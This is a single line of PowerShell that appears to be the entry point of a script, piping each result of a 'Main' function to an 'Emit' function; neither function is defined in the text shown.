Main | ForEach-Object { Emit $_ }
